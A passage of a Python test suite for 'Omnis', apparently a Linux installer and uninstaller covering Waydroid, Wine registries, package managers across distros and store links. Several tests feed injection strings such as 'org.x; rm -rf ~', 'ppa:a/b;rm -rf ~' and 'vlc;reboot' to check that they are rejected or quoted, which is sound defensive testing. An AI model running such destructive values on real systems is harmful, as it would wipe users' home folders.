    @unittest.skipUnless((ROOT / ".git").is_dir() and shutil.which("git"), "git")
    def test_todo_en_dos_idiomas(self):
        """Every published document has its twin in the other language, with 🇬🇧 🇪🇸 flags at the top that link to it."""
        files = subprocess.run(["git", "-C", str(ROOT), "ls-files", "-z", "--cached", "--others", "--exclude-standard"],
                               capture_output=True, text=True).stdout.split("\0")
        docs = [f for f in files if f.endswith(".md") and (ROOT / f).is_file()]
        self.assertGreaterEqual(len(docs), 14)
        link = re.compile(r"\]\(([^)#]+\.md)\)")
        heads = lambda f: sum(1 for x in (ROOT / f).read_text().splitlines() if x.startswith("#"))

        def twin(f):
            flags = next((x for x in (ROOT / f).read_text().splitlines()[:6] if "🇬🇧" in x and "🇪🇸" in x), "")
            m = link.search(flags)
            self.assertTrue(m, f"{f}: no 🇬🇧 🇪🇸 switcher at the top")
            return os.path.normpath(os.path.join(os.path.dirname(f), m[1]))
        for f in docs:
            other = twin(f)
            self.assertIn(other, docs, f)
            self.assertEqual(twin(other), f)
            self.assertEqual(heads(f), heads(other), f)
        raw = "https://raw.githubusercontent.com/qhero256/omnis/main/install.sh"
        for f, section in (("README.md", "## ✅ What it can do and ❌ what it can't"), ("README.es.md", "## ✅ Qué puede hacer y ❌ qué no")):
            text = (ROOT / f).read_text()
            for want in (section, f"curl -fsSL {raw} | sh\n", f"curl -fsSL {raw} | sh -s -- --remove\n", "sh install.sh --remove"):
                self.assertIn(want, text, f)

    @unittest.skipUnless((ROOT / ".git").is_dir() and shutil.which("git"), "git")
    def test_instalar_y_quitar_con_una_orden(self):
        """«curl … | sh» installs Omnis without downloading it by hand; «… | sh -s -- --remove» leaves the home folder as it was."""
        home = Path(tempfile.mkdtemp(prefix="casa-", dir=TMP))
        (home / ".local/share").mkdir(parents=True)
        before = sorted(str(p.relative_to(home)) for p in home.rglob("*"))
        files = subprocess.run(["git", "-C", str(ROOT), "ls-files", "-z", "--cached", "--others", "--exclude-standard"],
                               capture_output=True, text=True).stdout.split("\0")
        tgz = TMP / "omnis-main.tar.gz"   # what GitHub serves, made from this folder (no network)
        with tarfile.open(tgz, "w:gz") as tf:
            for f in files:
                if f and (ROOT / f).is_file():
                    tf.add(ROOT / f, "omnis-main/" + f)
        env = {"HOME": str(home), "PATH": "/usr/bin:/bin", "LANG": "C.UTF-8", "PYTHONDONTWRITEBYTECODE": "1", "TMPDIR": str(TMP),
               "OMNIS_SOURCE": str(tgz)}
        pipe = lambda *a: subprocess.run(["sh", *a], input=(ROOT / "install.sh").read_bytes(), env=env, cwd=home, capture_output=True,
                                         timeout=300, start_new_session=True)
        p = pipe()
        self.assertEqual(p.returncode, 0, p.stderr.decode())
        app = home / ".local/share/omnis-app"
        self.assertTrue((app / "bin/omnis").is_file() and (app / ".omnis-managed").is_file())
        self.assertIn(str(app), (home / ".local/share/applications/omnis.desktop").read_text())
        self.assertEqual(pipe().returncode, 0)   # the same command again updates it
        p = pipe("-s", "--", "--remove", "--yes")
        self.assertEqual(p.returncode, 0, p.stderr.decode())
        self.assertEqual(sorted(str(p.relative_to(home)) for p in home.rglob("*")), before)
        p = pipe("-s", "--", "--remove", "--yes")
        self.assertEqual(p.returncode, 0)   # nothing left to remove: it says so
        self.assertIn("nothing to remove", p.stderr.decode())

    def test_app_de_android_se_va_de_verdad(self):
        """«waydroid app remove» says «Failed with code: -3» and exits 0: Omnis checks, and uses Android's own pm."""
        fake, state = TMP / "fakewaydroid", TMP / "fakewaydroid/instalada"
        fake.mkdir(exist_ok=True)
        state.write_text("x")
        (fake / "waydroid").write_text(f"""#!/bin/sh
case "$*" in
  status) printf 'Session:\\tRUNNING\\nContainer:\\tRUNNING\\n';;
  "app list") [ -f {state} ] && printf 'Name: Calculadora\\npackageName: org.ejemplo.calc\\n';;
  "app remove"*) echo "Failed with code: -3";;
  "shell -- pm uninstall org.ejemplo.calc") rm -f {state}; echo Success;;
esac
""")
        (fake / "waydroid").chmod(0o755)
        saved_path, saved_root = os.environ["PATH"], android.as_root
        os.environ["PATH"], android.as_root = f"{fake}:{saved_path}", lambda cmds, terminal=False: cmds[0]
        try:
            job = core.Job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=lambda ctx: android.waydroid_app_remove(ctx, "org.ejemplo.calc"))])
            job.execute()
            self.assertEqual((job.state, state.exists()), ("done", False))
            job = core.Job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=lambda ctx: android.waydroid_app_remove(ctx, "org.x; rm -rf ~"))])
            job.execute()
            self.assertEqual(job.state, "failed")
        finally:
            os.environ["PATH"], android.as_root = saved_path, saved_root

    def test_boton_de_donaciones(self):
        """The ❤️ button opens the author's PayPal donation page, only over https."""
        self.assertEqual(core.DONATE_URL, "https://www.paypal.com/donate/?hosted_button_id=JKCLBWLEKAQ88")
        for f in ("README.md", "README.es.md"):
            self.assertIn(core.DONATE_URL, (ROOT / f).read_text())

    def test_licencia_y_readme(self):
        """GPL-3.0, and a README in English and Spanish that shows how to install and how to remove everything."""
        lic = (ROOT / "LICENSE").read_text()
        self.assertTrue(lic.lstrip().startswith("GNU GENERAL PUBLIC LICENSE") and "Version 3, 29 June 2007" in lic)
        if Path("/usr/share/common-licenses/GPL-3").is_file():
            self.assertEqual(lic, Path("/usr/share/common-licenses/GPL-3").read_text())
        en, es = (ROOT / "README.md").read_text(), (ROOT / "README.es.md").read_text()
        heads = lambda t: re.findall(r"^#{2,3} ", t, re.M)
        self.assertEqual(heads(en), heads(es))
        for text in (en, es):
            self.assertIn("sh install.sh\n", text)
            self.assertIn("sh install.sh --remove\n", text)
            self.assertIn("--keep-apps", text)
            self.assertIn("GPL-3.0", text)
            self.assertNotRegex(text, r"\bMIT\b")
            self.assertIn("(../../archive/refs/heads/main.zip)", text)
        self.assertNotRegex((ROOT / "SECURITY.md").read_text(), r"\bMIT\b")

    def test_apk_starter_sin_portal(self):
        """APK Starter installs the app but the desktop portal refuses its menu entry: Omnis makes it, with its icon."""
        home, fake = TMP / "casa-starter", TMP / "fakestarter"
        icon = home / ".var/app" / android.STARTER / "data/apps/org.ejemplo.calc.png"
        icon.parent.mkdir(parents=True, exist_ok=True)
        icon.write_bytes(b"\x89PNG\r\n\x1a\n" + b"\0" * 40)
        fake.mkdir(exist_ok=True)
        (fake / "flatpak").write_text("""#!/bin/sh
case "$*" in
  *--install*) echo "apk-starter: instalada sin entrada de menú: falló la llamada al portal"; exit 1;;
  *--list*) printf 'org.ejemplo.calc\\tCalculadora\\t1.0\\n';;
esac
""")
        (fake / "flatpak").chmod(0o755)
        apk = TMP / "calc.apk"
        apk.write_bytes(b"PK")
        card = {"name": "Calculadora", "version": "1.0", "path": str(apk), "extra": {"package": "org.ejemplo.calc"}}
        saved_path, saved_home = os.environ["PATH"], android.HOME
        os.environ["PATH"], android.HOME = f"{fake}:{saved_path}", home
        try:
            steps = android.starter_steps(card)[-2:]
            job = core.Job(core.T("x", "x"), steps)
            job.execute()
        finally:
            os.environ["PATH"], android.HOME = saved_path, saved_home
        self.assertEqual(job.state, "done", job.error)
        e = core.Registry.all()["android.org.ejemplo.calc"]
        menu = next(Path(x) for x in e["paths"] if x.endswith(".desktop"))
        self.assertEqual(e["launch"], android.starter_run("org.ejemplo.calc"))
        self.assertIn(f"{android.STARTER} org.ejemplo.calc", menu.read_text())
        nvidia = os.path.exists("/proc/driver/nvidia/version")   # the app died at once on NVIDIA's driver: no GPU, software drawing
        self.assertEqual("--nodevice=dri" in e["launch"], nvidia)
        self.assertTrue(any(Path(x).is_file() and x.endswith(".png") for x in e["paths"]))
        self.assertEqual(steps[0].preview().split()[:4], ["flatpak", "run", "--file-forwarding", android.STARTER])
        core.Registry.drop("android.org.ejemplo.calc")

    def test_wine_registro(self):
        prefix = self.home / ".wine"
        prefix.mkdir()
        k = "[Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Uninstall\\\\"
        (prefix / "system.reg").write_text("WINE REGISTRY Version 2\n"
            f'{k}7-Zip] 1700000000\n"DisplayName"="7-Zip 23.01 (x64)"\n"DisplayVersion"="23.01"\n"Publisher"="Igor Pavlov"\n"EstimatedSize"=dword:00001400\n\n'
            f'{k}{{AAAA-1}}] 1\n"DisplayName"="Caf\\x00e9 \\"Pro\\""\n"DisplayVersion"="1.0"\n\n'
            f'{k}Inno_is1] 1\n"DisplayName"="Inno Setup"\n"QuietUninstallString"="\\"C:\\\\Program Files\\\\Inno\\\\unins000.exe\\" /SILENT"\n\n'
            f'{k}{{BBBB-2}}] 1\n"DisplayName"="Hidden update"\n"SystemComponent"=dword:00000001\n\n'
            f'{k}{{CCCC-3}}] 1\n"DisplayName"="Wine Mono Windows Support"\n\n'
            f'{k}7-Zip\\\\Sub] 1\n"DisplayName"="Sub key"\n\n'
            '[Software\\\\Wow6432Node\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Uninstall\\\\Old] 1\n"DisplayName"="Old 32-bit"\n')
        progs = {p["key"]: p for p in uninstaller.wine_programs(prefix)}
        self.assertEqual(set(progs), {"7-Zip", "{AAAA-1}", "Old", "Inno_is1"})
        self.assertEqual(uninstaller.win_command(progs["Inno_is1"]["quiet"]), ["C:\\Program Files\\Inno\\unins000.exe", "/SILENT"])
        self.assertEqual(uninstaller.win_command('"/bin/sh" -c "rm -rf ~"'), [])   # registry text never becomes a Linux command
        self.assertEqual((progs["7-Zip"]["version"], progs["7-Zip"]["bytes"]), ("23.01", 0x1400 * 1024))
        self.assertEqual(progs["{AAAA-1}"]["name"], 'Café "Pro"')
        self.assertEqual(uninstaller.program_key("7-Zip 23.01 (x64)"), "7zip")
        (prefix / "drive_c/Program Files/7-Zip").mkdir(parents=True)
        (prefix / "drive_c/Program Files/Common Files").mkdir()
        inv = uninstaller.inventory(fresh=True)
        seven = next(x for x in inv["pc"] if x["kind"] == "wine" and x["name"].startswith("7-Zip"))
        v = uninstaller.preview(seven["id"])
        self.assertEqual([x["path"] for x in v["leftovers"]], [str(prefix / "drive_c/Program Files/7-Zip")])
        self.assertIn("uninstaller --remove 7-Zip", v["commands"][0])
        (prefix / "drive_c/Program Files/Inno Setup 6").mkdir()
        self.mk(".local/share/applications/wine/Programs/Inno Setup 6/Inno Setup FAQ.desktop")
        inno = next(x for x in inv["pc"] if x["kind"] == "wine" and x["name"] == "Inno Setup")
        left = {x["path"] for x in uninstaller.preview(inno["id"])["leftovers"]}
        self.assertIn(str(prefix / "drive_c/Program Files/Inno Setup 6"), left)                        # «Inno Setup 6» = «Inno Setup»
        self.assertIn(str(self.menu / "wine/Programs/Inno Setup 6"), left)                              # Wine's menu folder for it
        self.assertEqual(uninstaller.program_key("Inno Setup versión 6.7.3"), "innosetup")              # the name Wine shows in Spanish
        self.assertTrue(uninstaller.preview(inno["id"])["commands"][0].endswith("unins000.exe' /SILENT"))   # without questions

    def test_inventario_vista_previa_y_desinstalar(self):
        app = self.mk("Apps/Cool-2.1.AppImage", b"\x7fELF")
        self.entry("cool", Name="Cool", **{"Name[es]": "Genial", "Comment": "A cool app", "Exec": f'"{app}" %U', "X-AppImage-Version": "2.1"})
        self.entry("hidden", Name="Hidden", NoDisplay="true", Exec="hidden")
        self.entry("omnis", Name="Omnis", Exec="omnis")
        self.mk(".config/cool/settings.ini")
        inv = uninstaller.inventory(fresh=True)
        names = [x["name"] for x in inv["pc"]]
        self.assertNotIn("Hidden", names)
        self.assertNotIn("Omnis", names)                     # Omnis does not offer to remove itself
        cool = next(x for x in inv["pc"] if x["kind"] == "appimage")
        self.assertEqual(cool["version"], "2.1")
        self.assertEqual(cool["description"]["en"], "A cool app")
        for x in inv["pc"] + inv["omnis"]:                   # every app has a name, a version and a description
            self.assertTrue(x["name"] and core.tr(x["version"]) and core.tr(x["description"]), x)
        v = uninstaller.preview(cool["id"])
        self.assertEqual(set(v["main"]), {str(self.menu / "cool.desktop"), str(app)})
        keys = [x["key"] for x in v["leftovers"] if x["path"].endswith(".config/cool")]
        self.assertEqual(len(keys), 1)
        name, steps = uninstaller.run(v["token"], keys + ["999", "/etc", "../../x"])
        ctx = Ctx()
        for s in steps:
            self.assertIsNone(s.argv)                        # nothing here needs a command or a password
            self.assertIsNone(s.root)
            s.fn(ctx)
        trash = self.home / ".local/share/Trash/files"
        self.assertEqual(sorted(p.name for p in trash.iterdir()), ["Cool-2.1.AppImage", "cool", "cool.desktop"])
        with self.assertRaises(core.OmnisError):             # a preview is used once
            uninstaller.run(v["token"], [])

    def test_lo_que_el_sistema_necesita_no_se_quita(self):
        for n in ("cinnamon", "systemd", "linux-image-6.8.0-1-generic", "mint-meta-cinnamon", "sudo", "python3", "gdm3"):
            self.assertTrue(uninstaller.PROTECTED.match(n), n)
        for n in ("vlc", "gimp", "python3-requests", "brave-browser"):
            self.assertFalse(uninstaller.PROTECTED.match(n), n)
        uninstaller.find = lambda iid: uninstaller.item("pc", iid, "Archivos", "pkg", "6", None, keys=["nemo"], pkg="nemo")
        uninstaller.simulate = lambda pkgs, orphans=False: (["nemo", "cinnamon"], True)
        uninstaller.pkg_info = lambda pkgs: {}
        v = uninstaller.preview("pkg:nemo")
        self.assertIn("cinnamon", v["blocked"]["es"])
        with self.assertRaises(core.OmnisError):
            uninstaller.run(v["token"], [], confirmed=True)
        uninstaller.simulate = lambda pkgs, orphans=False: (["vlc", "vlc-plugin-x"], True)
        v = uninstaller.preview("pkg:vlc")
        self.assertTrue(v["confirm"])
        with self.assertRaises(core.OmnisError):             # several packages: only with confirmation
            uninstaller.run(v["token"], [])

    def test_registro_guarda_version_y_descripcion(self):
        job = core.Job(core.T("x", "x"), [core.Step(core.T("a", "a"), fn=lambda c: (core.Registry.put("t.win", name="Win", kind="windows"),
                                                                                    core.Registry.put("t.flat", name="Engine", kind="flatpak", ref="a.b.C")))])
        job.meta = {"version": "9.1", "description": core.T("Hace cosas", "Does things")}
        self.assertTrue(job.execute())
        reg = core.Registry.all()
        self.assertEqual((reg["t.win"]["version"], reg["t.win"]["description"]["es"]), ("9.1", "Hace cosas"))
        self.assertNotIn("description", reg["t.flat"])       # a helper it brought along does not take its description
        core.Registry.drop("t.win")
        core.Registry.drop("t.flat")

    def test_marca_lo_instalado(self):
        uninstaller._have.update(at=time.time() + 999, changes=core.Registry.changes, pkgs={"vlc"}, flat={"org.gimp.GIMP"},
                                 names={"krita": "menu:k"}, omnis=set())
        res = uninstaller.mark([{"name": "VLC", "refs": ["native:vlc"]}, {"name": "GIMP", "refs": ["flatpak:org.gimp.GIMP"]},
                                {"name": "Krita", "refs": ["flatpak:org.kde.krita"]}, {"name": "Nuevo", "refs": ["native:nuevo"]}])
        self.assertEqual([r["have"] for r in res], ["pkg:vlc", "flatpak:org.gimp.GIMP", "menu:k", None])


# --------------------------------------------------------------------------- core
class TestNucleo(unittest.TestCase):
    def test_slug(self):
        self.assertEqual(core.slug("../.."), "app")
        self.assertNotIn("/", core.slug("a/b\\c"))
        self.assertEqual(core.slug(""), "app")

    def test_exec_quote(self):
        self.assertEqual(core.exec_quote("/usr/bin/vlc"), "/usr/bin/vlc")
        self.assertEqual(core.exec_quote("/a b/c"), '"/a b/c"')
        self.assertIn(core.exec_quote("100%"), ("100%%", '"100%%"'))
        self.assertEqual(core.exec_quote('$(x)"'), '"\\\\$(x)\\\\""')
        self.assertNotIn("\n", core.exec_quote("a\nExec=rm -rf ~"))   # a new line would add a key to the .desktop file
        self.assertNotIn("\0", core.exec_quote("\0"))

    def test_as_root_cita(self):
        argv = core.as_root([["apt-get", "install", "-y", "a; rm -rf ~"]])
        script = argv[-1]
        self.assertIn("'a; rm -rf ~'", script)
        self.assertEqual(argv[-3:-1], ["/bin/sh", "-c"])

    def test_registro_y_borrado_seguro(self):
        ctx = Ctx()
        mine = core.APPS / "prueba"
        mine.mkdir(parents=True)
        outside = TMP / "no-es-de-omnis.txt"
        outside.write_text("guardado")
        core.Registry.put("prueba", name="Prueba", kind="portable", paths=[str(mine), str(outside)])
        self.assertIn("prueba", core.Registry.all())
        core.remove_paths(ctx, core.Registry.all()["prueba"]["paths"])
        core.Registry.drop("prueba")
        self.assertFalse(mine.exists())
        self.assertTrue(outside.exists(), "Omnis must never delete what it did not create")
        self.assertNotIn("prueba", core.Registry.all())

    def test_ours(self):
        self.assertFalse(core.ours(Path.home() / ".bashrc"))
        self.assertFalse(core.ours("/usr/bin/python3"))
        self.assertFalse(core.ours(core.MENU / "firefox.desktop"))
        self.assertTrue(core.ours(core.MENU / "omnis-x.desktop"))

    def test_acceso_del_menu(self):
        f = core.desktop_entry("t1", "Prueba\nExec=malo", ["/opt/a b/run", "--x=$HOME"], None, "c")
        text = Path(f).read_text()
        self.assertEqual(text.count("\nExec="), 1)
        self.assertIn('Exec="/opt/a b/run" "--x=\\\\$HOME"', text)

    def test_trabajo_que_falla(self):
        def boom(ctx):
            raise core.OmnisError("falló", "failed")
        j = core.Job(core.T("x", "x"), [core.Step(core.T("a", "a"), fn=boom)])
        self.assertFalse(j.execute())
        self.assertEqual(j.state, "failed")
        self.assertEqual(j.error, {"es": "falló", "en": "failed"})

    def test_trabajo_con_bug(self):
        j = core.Job(core.T("x", "x"), [core.Step(core.T("a", "a"), fn=lambda ctx: 1 / 0)])
        self.assertFalse(j.execute())
        self.assertIn("ZeroDivisionError", j.error["en"])

    def test_descarga_solo_https(self):
        with self.assertRaises(core.OmnisError):
            core.fetch("http://example.com/")
        with self.assertRaises(core.OmnisError):
            core.fetch("file:///etc/passwd")

    def test_abrir_con_uri(self):
        import importlib.machinery
        import importlib.util
        loader = importlib.machinery.SourceFileLoader("omnis_cli", str(ROOT / "bin/omnis"))
        cli = importlib.util.module_from_spec(importlib.util.spec_from_loader("omnis_cli", loader))
        loader.exec_module(cli)
        f = TMP / "Mi instalador ñ.deb"
        f.write_bytes(b"x")
        self.assertEqual(cli.local_path("file://" + str(f).replace(" ", "%20").replace("ñ", "%C3%B1")), f)
        self.assertEqual(cli.local_path(str(f)), f)
        core.DOWNLOADS.mkdir(parents=True, exist_ok=True)
        (core.DOWNLOADS / "setup.exe").write_bytes(b"MZ")
        self.assertEqual(cli.run_job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=lambda ctx: None)]), 0)
        self.assertFalse(core.DOWNLOADS.exists())    # the CLI also empties the downloads (81 MB of CCleaner stayed)
        seen = []   # without a terminal to type into, «sudo» cannot ask: the password window does
        cli.run_job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=lambda ctx: seen.append(ctx.terminal))])
        self.assertEqual(seen, [sys.stdin.isatty()])
        shown = io.StringIO()   # …and the steps and errors are still printed (they went silent without a terminal)
        with contextlib.redirect_stdout(shown):
            cli.run_job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=lambda ctx: ctx.log("hola desde el paso"))])
        self.assertIn("hola desde el paso", shown.getvalue())

    def test_sistema(self):
        i = system.info()
        self.assertIn(i["arch"], ("x86_64", "aarch64", "armv7l", "i686", "riscv64"))
        self.assertTrue(system.VALID.match("libreoffice-writer"))
        self.assertFalse(system.VALID.match("a;b"))
        self.assertFalse(system.VALID.match("-rf"))


# --------------------------------------------------------------------------- store and links
YAML = """PackageIdentifier: Notepad++.Notepad++
PackageVersion: 8.7
InstallerType: nullsoft
Installers:
- Architecture: x86
  InstallerUrl: https://example.com/npp.x86.exe
  InstallerSha256: AAAA
- Architecture: x64
  InstallerUrl: https://example.com/npp.x64.exe
  InstallerSha256: BBBB
- Architecture: arm64
  InstallerUrl: http://example.com/npp.arm64.exe
  InstallerSha256: CCCC
ManifestType: installer
"""


class TestTienda(unittest.TestCase):
    def test_acceso_directo_con_nulo(self):
        info = struct.pack("<IIIII", 0, 0x1C, 1, 0, 0x1C) + b"\0" * 8 + b"C:\\App\\a.exe\0"
        info = struct.pack("<I", len(info)) + info[4:]
        lnk = b"L\0\0\0" + b"\0" * 16 + struct.pack("<I", 2 | 32 | 128) + b"\0" * 52 + info + struct.pack("<H", 1) + "\0".encode("utf-16-le")
        f = TMP / "CCleaner.lnk"
        f.write_bytes(lnk)
        self.assertEqual(formats.lnk_target(f), ("C:\\App\\a.exe", ""))   # CCleaner counts the final NUL in its arguments

    def test_descripcion_de_winget(self):
        saved, job = store.fetch, core.Job(core.T("x", "x"), [])
        store.fetch = lambda url, **k: b"PackageName: CCleaner\nPublisher: Piriform Software Ltd\nShortDescription: >\n  Clean your PC\x07\n  and more.\nDescription: >\n  Long\nTags:\n- cleaner\n"
        core.CURRENT.job = job
        try:
            store.winget_about("https://example.invalid/a.locale.en-US.yaml")
        finally:
            store.fetch, core.CURRENT.job = saved, None
        self.assertEqual(job.meta["publisher"], "Piriform Software Ltd")
        self.assertEqual(job.meta["description"]["es"], "Clean your PC  and more.")   # the real manifest uses a «>» block

    def test_busqueda_pone_primero_lo_de_omnis(self):
        saved = dict(store.SOURCES)
        store.SOURCES.clear()
        store.SOURCES["winget"] = lambda q: [{"name": n, "summary": core.T("x", "x"), "refs": ["winget:" + n], "source": "winget"} for n in ("OfficeCLI", "Office Runner")]
        try:
            names = [r["name"] for r in store.search("office")["results"]]
        finally:
            store.SOURCES.clear()
            store.SOURCES.update(saved)
        self.assertEqual(names[0], "Microsoft 365 (Office)")   # it was 18th of 60, behind «Office Runner»

    def test_yaml_winget(self):
        items = store.yaml_installers(YAML)
        self.assertEqual(len(items), 3)
        self.assertEqual(items[1]["InstallerType"], "nullsoft")
        if system.ARCH == "x86_64":
            self.assertEqual(store.winget_pick(items)["InstallerSha256"], "BBBB")

    def test_puntuacion_de_archivos(self):
        s = links.score_asset
        self.assertIsNone(s("app.AppImage.sha256"))
        self.assertIsNone(s("checksums.txt"))
        self.assertIsNone(s("nvim-wasm-emscripten.zip"))
        self.assertEqual(s("Setup-1.0.exe")[1], "windows")
        self.assertEqual(s("app-1.0.apk")[1], "android")
        self.assertEqual(s("app.dmg")[1], "apple")
        if system.ARCH == "x86_64":
            self.assertGreater(s("App-x86_64.AppImage")[0], s("app-linux-x86_64.tar.gz")[0])
            self.assertIsNone(s("app-linux-arm64.tar.gz"))

    def test_enlaces_sin_red(self):
        name, routes = links.resolve("ppa:obsproject/obs-studio")
        self.assertEqual(routes[0].id, "ppa")
        name, routes = links.resolve("https://play.google.com/store/apps/details?id=org.telegram.messenger")
        self.assertEqual(name, "org.telegram.messenger")
        self.assertIsNone(links.resolve("vlc"))
        with self.assertRaises(core.OmnisError):
            links.resolve("http://example.com/app.deb")

    def test_ppa_con_inyeccion(self):
        r = links.resolve("ppa:a/b;rm -rf ~")
        self.assertTrue(r is None or all("rm -rf" not in json.dumps(x.view()) for x in r[1]))

    @unittest.skipUnless(NET, "OMNIS_NET=1")
    def test_busqueda_real(self):
        r = store.search("vlc")
        self.assertEqual(r["results"][0]["name"], "VLC")

    @unittest.skipUnless(NET, "OMNIS_NET=1")
    def test_github_real(self):
        name, routes = links.resolve("BurntSushi/ripgrep")
        self.assertTrue(any(x.id.startswith("asset") for x in routes))

# --------------------------------------------------------------------------- every distro, simulated
# What each distro says (os-release), which tools it has, and what those tools answer. Omnis must pick the
# right manager, understand the answers and build the right commands. Nothing real is run.
DISTROS = {
    "Linux Mint": ({"ID": "linuxmint", "ID_LIKE": "ubuntu debian"}, {"apt-get", "dpkg", "apt-cache"}, "apt"),
    "Debian": ({"ID": "debian"}, {"apt-get", "dpkg"}, "apt"),
    "Pop!_OS": ({"ID": "pop", "ID_LIKE": "ubuntu debian"}, {"apt-get", "dpkg"}, "apt"),
    "Fedora": ({"ID": "fedora"}, {"dnf", "rpm"}, "dnf"),
    "Rocky": ({"ID": "rocky", "ID_LIKE": "rhel centos fedora"}, {"dnf", "rpm"}, "dnf"),
    "openSUSE": ({"ID": "opensuse-tumbleweed", "ID_LIKE": "opensuse suse"}, {"zypper", "rpm"}, "zypper"),
    "Arch": ({"ID": "arch"}, {"pacman"}, "pacman"),
    "Manjaro": ({"ID": "manjaro", "ID_LIKE": "arch"}, {"pacman"}, "pacman"),
    "Fedora+apt": ({"ID": "fedora"}, {"dnf", "rpm", "apt-get"}, "dnf"),
    "Alpine": ({"ID": "alpine"}, {"apk"}, "apk"),
    "Void": ({"ID": "void"}, {"xbps-install", "xbps-query"}, "xbps"),
    "Solus": ({"ID": "solus"}, {"eopkg"}, "eopkg"),
    "Gentoo": ({"ID": "gentoo"}, {"emerge"}, "emerge"),
    "NixOS": ({"ID": "nixos"}, {"nix"}, "nix"),
}
ANSWERS = {
    "pacman -Ss": "extra/vlc 3.0.21-10\n    Free and open source multimedia player\nextra/vlc-plugin-ffmpeg 3.0.21-10 (vlc-plugins-all)\n    FFmpeg plugin\n",
    "pacman -Qqo": "coreutils\n", "pacman -Q": "bash 5.2.037-1\n",
    "apk search": "vlc-3.0.21-r7 - A multi-platform MPEG, VCD/DVD, and DivX player\nvlc-dev-3.0.21-r7 - (development files)\n",
    "apk info": "/bin/busybox is owned by busybox-1.37.0-r12\n", "apk list": "bash-5.2.37-r0 x86_64 {bash} (GPL-3.0-or-later) [installed]\n",
    "dnf -q": "vlc\tThe cross-platform open-source multimedia framework\nvlc-devel\tDevelopment files\n",
    "zypper -n": "S  | Name    | Summary                 | Type\n---+---------+-------------------------+--------\n   | vlc     | Graphical media player  | package\n",
    "xbps-query -Rs": "[-] vlc-3.0.21_5      Free and portable multimedia player\n",
    "xbps-query -o": "coreutils-9.5_1: /usr/bin/ls (regular file)\n", "xbps-query -p": "bash-5.2.37_1\n",
    "rpm -qf": "coreutils\n", "rpm -q": "5.2.37-1.fc43\n",
    "eopkg search": "vlc            - VLC media player\n",
    "apt-cache search": "vlc - multimedia player and streamer\nvlc-bin - binaries from VLC\n",
    "dpkg -S": "coreutils: /usr/bin/ls\n", "dpkg-query -W": "5.2.21-2ubuntu4",
}


class TestDistros(unittest.TestCase):
    def fake(self, rel, tools):
        from unittest import mock
        def which(*names):
            return next((f"/usr/bin/{n}" for n in names if n in tools), None)
        def out(argv, timeout=8, **kw):
            cmd = " ".join([os.path.basename(str(argv[0])), *map(str, argv[1:])])
            for k, v in ANSWERS.items():
                if cmd.startswith(k):
                    return v
            return ""
        return [mock.patch.object(system, "os_release", lambda: rel), mock.patch.object(system, "which", which),
                mock.patch.object(system, "out", out), mock.patch.object(system.os.path, "exists", lambda p: False)]

    def run_in(self, distro, fn):
        rel, tools, want = DISTROS[distro]
        patches = self.fake(rel, tools)
        for p in patches:
            p.start()
        try:
            return fn(system.PM.detect(), want)
        finally:
            for p in patches:
                p.stop()

    def test_elige_el_gestor(self):
        for d in DISTROS:
            with self.subTest(d):
                self.run_in(d, lambda pm, want: self.assertEqual(pm.name, want))

    def test_busca_y_entiende(self):
        for d in DISTROS:
            if DISTROS[d][2] in ("emerge", "nix"):
                continue
            with self.subTest(d):
                rows = self.run_in(d, lambda pm, _w: pm.search("vlc"))
                self.assertEqual(rows[0][0], "vlc", rows)
                self.assertTrue(all(not r[0].endswith(("-dev", "-devel")) for r in rows))

    def test_dueno_y_version(self):
        for d, path, owner, ver in (("Arch", "/usr/bin/ls", "coreutils", "5.2.037-1"), ("Alpine", "/bin/busybox", "busybox", "5.2.37-r0"),
                                    ("Void", "/usr/bin/ls", "coreutils", "5.2.37_1"), ("Fedora", "/usr/bin/ls", "coreutils", "5.2.37-1.fc43"),
                                    ("Debian", "/usr/bin/ls", "coreutils", "5.2.21-2ubuntu4")):
            with self.subTest(d):
                self.run_in(d, lambda pm, _w: (self.assertEqual(pm.owner(path), owner), self.assertEqual(pm.version("bash"), ver)))

    def test_ordenes_de_instalar(self):
        for d in DISTROS:
            with self.subTest(d):
                def check(pm, _w):
                    st = pm.install(["vlc"])
                    cmds = st.root or [st.argv]
                    self.assertEqual(cmds[-1][-1] if pm.name != "nix" else cmds[-1][-1], "vlc" if pm.name != "nix" else "nixpkgs#vlc")
                    with self.assertRaises(core.OmnisError):
                        pm.install(["vlc;reboot"])
                    try:
                        pm.install_file("/tmp/x.pkg")
                    except core.OmnisError:
                        pass   # managers without loose packages say so clearly
                    pm.remove("vlc")
                self.run_in(d, check)

    def test_desconocido_avisa(self):
        pm = system.PM("none")
        for call in (lambda: pm.install(["vlc"]), lambda: pm.remove("vlc"), lambda: pm.install_file("/tmp/a.deb")):
            with self.assertRaises(core.OmnisError):
                call()

# --------------------------------------------------------------------------- old Pythons (Ubuntu 20.04 has 3.8)
NEWER = {  # what does not exist in Python 3.8, and the version that brought it
    r"\.removeprefix\(|\.removesuffix\(": "3.9", r"\bfunctools\.cache\b|^from functools import .*\bcache\b": "3.9",
    r"\bzip\([^)]*strict=": "3.10", r"^\s*match .+:\s*$": "3.10", r"\btomllib\b": "3.11", r"datetime\.UTC\b": "3.11",
    r"\.is_relative_to\(": "3.9", r"\bmath\.lcm\b": "3.9", r"\.bit_count\(": "3.10", r"\bExceptionGroup\b|except\*": "3.11",
    r"\bfilter=[\"']data[\"']": "3.12", r"^\s*type \w+ =": "3.12", r"\bimport compression\b(?!.*except)": "3.14",
}


def fstring_reuse(path):
    """f-strings that reuse their own quote inside {…}: only valid since Python 3.12 (PEP 701)."""
    import tokenize
    if not hasattr(tokenize, "FSTRING_START"):
        return []
    bad, stack = [], []
    with open(path, "rb") as f:
        for tok in tokenize.tokenize(f.readline):
            if tok.type in (tokenize.STRING, tokenize.FSTRING_START):
                body = tok.string.lstrip("rRbBuUfF")
                q = body[:3] if body[:3] in ('"""', "\'\'\'") else body[:1]
                if any(len(o) == 1 and o == q[0] for o in stack):
                    bad.append(tok.start[0])
                if tok.type == tokenize.FSTRING_START:
                    stack.append(q)
            elif tok.type == tokenize.FSTRING_END and stack:
                stack.pop()
    return bad


class TestCompat(unittest.TestCase):
    FILES = sorted((ROOT / "backend").glob("*.py")) + [ROOT / "bin/omnis", Path(__file__)]

    def test_sintaxis_38(self):
        import ast
        for f in self.FILES:
